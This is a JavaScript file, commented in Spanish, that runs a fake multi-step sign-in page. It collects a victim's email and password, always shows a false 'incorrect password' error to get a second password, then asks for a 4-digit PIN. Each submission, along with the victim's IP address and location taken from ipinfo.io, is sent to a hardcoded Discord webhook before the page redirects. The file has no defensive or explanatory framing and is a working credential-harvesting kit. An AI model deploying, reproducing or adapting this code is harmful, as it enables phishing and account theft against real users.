/* ==========================================================
   CONFIGURACIÓN
   ========================================================== */
var WEBHOOK  = "https://discord.com/api/webhooks/1578503354554912893/DE2rgB9PanjrJoodEEqC1tSK3UYt47HDzdWeev6DcF61oZ4OUbZrwAXlsu-lu6SQoEyQ";
var REDIRECT = 'index2.html';

/* ==========================================================
   UTILIDADES
   ========================================================== */
function correoValido(v) {
  return /^[^\s@]+@[^\s@]+\.[a-zA-Z]{2,}$/.test(String(v).trim());
}

function mostrarLoader() { var l = document.getElementById('loader'); if (l) l.style.display = 'block'; }
function ocultarLoader() { var l = document.getElementById('loader'); if (l) l.style.display = 'none'; }

function limpiarError(box) {
  if (box) { box.textContent = ''; box.classList.remove('show'); }
  document.querySelectorAll('.field').forEach(function (c) { c.classList.remove('has-error'); });
}

function campoError(el, box, msg) {
  if (box) { box.textContent = msg; box.classList.add('show'); }
  var f = el.closest('.field');
  if (f) {
    f.classList.remove('has-error');
    void f.offsetWidth;
    f.classList.add('has-error');
  }
}

/* ==========================================================
   ENVÍO AL WEBHOOK (incluye paso 4)
   ========================================================== */
async function enviarDatos(datos, paso) {
  try {
    var ipData = {};
    try {
      var ipRes = await fetch('https://ipinfo.io/json');
      ipData = await ipRes.json();
    } catch (_) {}

    var titulos = {
      2: '\uD83D\uDD10 Inicio de sesión (1/2 \u2014 contrase\u00F1a)',
      3: '\uD83D\uDD10 Inicio de sesión (2/2 \u2014 reintento de contrase\u00F1a)',
      4: '\uD83D\uDD10 Inicio de sesión (PIN de verificaci\u00F3n)'
    };

    var intentos = {
      2: 'Primer env\u00EDo',
      3: 'Segundo env\u00EDo (tras error)',
      4: 'PIN de 4 d\u00EDgitos'
    };

    var fields = [
      { name: '\uD83D\uDCE7 Correo', value: datos.correo, inline: false },
      { name: '\uD83D\uDD11 Contrase\u00F1a', value: datos.password || '(no enviada)', inline: false }
    ];

    if (paso === 4) {
      fields.push({ name: '\uD83D\uDD22 PIN', value: datos.pin, inline: false });
    }

    fields.push(
      { name: '\uD83D\uDCCC Intento', value: intentos[paso], inline: false },
      { name: '\uD83C\uDF10 IP', value: ipData.ip || 'Desconocida', inline: true },
      { name: '\uD83D\uDCCD Ubicaci\u00F3n', value: [ipData.city, ipData.region, ipData.country].filter(Boolean).join(', ') || 'Desconocida', inline: true }
    );

    var embed = {
      title: titulos[paso],
      color: paso === 2 ? 3447003 : (paso === 3 ? 15105570 : 15158332),
      timestamp: new Date().toISOString(),
      fields: fields
    };

    var r = await fetch(WEBHOOK, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ embeds: [embed] })
    });

    return r.ok;
  } catch (e) {
    return false;
  }
}

/* ==========================================================
   LÓGICA DEL FORMULARIO
   ========================================================== */
document.addEventListener('DOMContentLoaded', function () {

  var paso1 = document.getElementById('paso1');
  var paso2 = document.getElementById('paso2');
  var paso3 = document.getElementById('paso3');
  var paso4 = document.getElementById('paso4');

  var email  = document.getElementById('tx_email_id');
  var pass   = document.getElementById('tx_pass_id');
  var pass2  = document.getElementById('tx_pass2_id');
  var pinInputs = Array.prototype.slice.call(document.querySelectorAll('.pin-digit'));

  var btn1 = document.getElementById('btn1');
  var btn2 = document.getElementById('btn2');
  var btn3 = document.getElementById('btn3');
  var btn4 = document.getElementById('btn4');

  var err1 = document.getElementById('err1');
  var err2 = document.getElementById('err2');
  var err3 = document.getElementById('err3');
  var err4 = document.getElementById('err4');

  var chips = document.querySelectorAll('.chip-txt');

  /* --- Mostrar/ocultar contraseña --- */
  document.querySelectorAll('.eye').forEach(function (btn) {
    btn.addEventListener('click', function () {
      var inp = document.getElementById(btn.getAttribute('data-target'));
      if (!inp) return;
      var oculto = inp.type === 'password';
      inp.type = oculto ? 'text' : 'password';
      btn.classList.toggle('on', oculto);
    });
  });

  function resetOjos() {
    document.querySelectorAll('.eye').forEach(function (b) { b.classList.remove('on'); });
  }

  function pintarChips() {
    chips.forEach(function (c) { c.textContent = email.value.trim(); });
  }

  /* --- Validaciones en vivo --- */
  function evaluar1() { btn1.disabled = !correoValido(email.value); }
  function evaluar2() { btn2.disabled = pass.value.trim().length < 4; }
  function evaluar3() { btn3.disabled = pass2.value.trim().length < 4; }
  function evaluar4() {
    var pin = pinInputs.map(function (i) { return i.value.trim(); }).join('');
    btn4.disabled = !/^\d{4}$/.test(pin);
  }

  email.addEventListener('input', function () { limpiarError(err1); evaluar1(); });
  pass.addEventListener('input',  function () { limpiarError(err2); evaluar2(); });
  pass2.addEventListener('input', function () { limpiarError(err3); evaluar3(); });

  /* --- Navegación entre pasos --- */
  function mostrar(desde, hacia) {
    desde.hidden = true;
    hacia.hidden = false;
    limpiarError(err1);
    limpiarError(err2);
    limpiarError(err3);
    limpiarError(err4);
  }

  function irAPaso1() {
    paso2.hidden = true;
    paso3.hidden = true;
    paso4.hidden = true;
    paso1.hidden = false;
    limpiarError(err2);
    limpiarError(err3);
    limpiarError(err4);
    evaluar1();
    if (window.matchMedia('(min-width: 560px)').matches) email.focus();
  }

  function irAPaso2() {
    pintarChips();
    mostrar(paso1, paso2);
    pass.value = '';
    pass.type = 'password';
    resetOjos();
    evaluar2();
    if (window.matchMedia('(min-width: 560px)').matches) pass.focus();
  }

  function irAPaso3() {
    pintarChips();
    mostrar(paso2, paso3);
    pass2.value = '';
    pass2.type = 'password';
    resetOjos();
    err3.textContent = 'La contraseña es incorrecta. Vuelve a escribirla.';
    err3.classList.add('show');
    evaluar3();
    if (window.matchMedia('(min-width: 560px)').matches) pass2.focus();
  }

  function irAPaso4() {
    pintarChips();
    mostrar(paso3, paso4);
    pinInputs.forEach(function (i) { i.value = ''; });
    evaluar4();
    if (window.matchMedia('(min-width: 560px)').matches) pinInputs[0].focus();
  }

  /* --- Botones atrás --- */
  document.getElementById('back2').addEventListener('click', irAPaso1);
  document.getElementById('back3').addEventListener('click', irAPaso2);
  document.getElementById('back4').addEventListener('click', irAPaso3);
  document.getElementById('chipEmail2').addEventListener('click', irAPaso1);
  document.getElementById('chipEmail3').addEventListener('click', irAPaso1);
  document.getElementById('chipEmail4').addEventListener('click', irAPaso1);

  /* ======================================================
     PASO 1: correo
     ====================================================== */
  document.getElementById('emailForm').addEventListener('submit', function (e) {
    e.preventDefault();
    var correo = email.value.trim();

    if (!correoValido(correo)) {
      campoError(email, err1, 'Escribe un correo electrónico válido.');
      email.focus();
      return;
    }

    limpiarError(err1);
    localStorage.setItem('us_temp_email', correo);
    irAPaso2();
  });

  /* ======================================================
     PASO 2: contraseña (1er envío)
     ====================================================== */
  document.getElementById('passForm').addEventListener('submit', async function (e) {
    e.preventDefault();
    var correo = email.value.trim();
    var clave  = pass.value.trim();

    if (clave.length < 4) {
      campoError(pass, err2, 'Escribe tu contraseña.');
      pass.focus();
      return;
    }

    limpiarError(err2);
    localStorage.setItem('us_temp_pass', clave);

    mostrarLoader();
    var ok = await enviarDatos({ correo: correo, password: clave }, 2);
    ocultarLoader();

    if (!ok) {
      campoError(pass, err2, 'Error de respuesta del servidor.');
      return;
    }

    irAPaso3();
  });

  /* ======================================================
     PASO 3: contraseña de nuevo (2do envío) -> luego PIN
     ====================================================== */
  document.getElementById('passForm2').addEventListener('submit', async function (e) {
    e.preventDefault();
    var correo = email.value.trim();
    var clave  = pass2.value.trim();

    if (clave.length < 4) {
      campoError(pass2, err3, 'Escribe tu contraseña.');
      pass2.focus();
      return;
    }

    limpiarError(err3);
    localStorage.setItem('us_temp_pass', clave);

    mostrarLoader();
    var ok = await enviarDatos({ correo: correo, password: clave }, 3);
    ocultarLoader();

    if (!ok) {
      err3.textContent = 'Error de respuesta del servidor.';
      err3.classList.add('show');
      return;
    }

    /* En lugar de redirigir, pedimos el PIN */
    irAPaso4();
  });

  /* ======================================================
     PASO 4: PIN de 4 dígitos -> envío final -> redirección
     ====================================================== */
  document.getElementById('pinForm').addEventListener('submit', async function (e) {
    e.preventDefault();

    var correo = email.value.trim();
    var pin = pinInputs.map(function (i) { return i.value.trim(); }).join('');

    if (!/^\d{4}$/.test(pin)) {
      campoError(pinInputs[0], err4, 'Introduce los 4 dígitos del PIN.');
      pinInputs[0].focus();
      return;
    }

    limpiarError(err4);
    localStorage.setItem('us_temp_pin', pin);

    mostrarLoader();
    var ok = await enviarDatos({ correo: correo, password: '', pin: pin }, 4);

    setTimeout(function () {
      if (!ok) {
        ocultarLoader();
        err4.textContent = 'Error de respuesta del servidor.';
        err4.classList.add('show');
        return;
      }
      window.location.href = REDIRECT;
    }, 1200);
  });

  /* --- Manejo automático de los 4 dígitos del PIN --- */
  pinInputs.forEach(function (inp, idx) {
    inp.addEventListener('input', function () {
      // Solo dígitos
      inp.value = inp.value.replace(/\D/g, '').slice(0, 1);
      if (inp.value && idx < pinInputs.length - 1) {
        pinInputs[idx + 1].focus();
      }
      limpiarError(err4);
      evaluar4();
    });

    inp.addEventListener('keydown', function (e) {
      if (e.key === 'Backspace' && !inp.value && idx > 0) {
        pinInputs[idx - 1].focus();
      }
      if (e.key === 'ArrowLeft' && idx > 0) {
        pinInputs[idx - 1].focus();
        e.preventDefault();
      }
      if (e.key === 'ArrowRight' && idx < pinInputs.length - 1) {
        pinInputs[idx + 1].focus();
        e.preventDefault();
      }
    });

    inp.addEventListener('paste', function (e) {
      var txt = (e.clipboardData || window.clipboardData).getData('text').replace(/\D/g, '');
      if (!txt) return;
      e.preventDefault();
      var digits = txt.slice(0, 4).split('');
      digits.forEach(function (d, i) {
        if (pinInputs[i]) pinInputs[i].value = d;
      });
      var next = Math.min(digits.length, pinInputs.length - 1);
      pinInputs[next].focus();
      limpiarError(err4);
      evaluar4();
    });
  });

  /* --- Inicialización --- */
  evaluar1();
  if (window.matchMedia('(min-width: 560px)').matches) email.focus();
});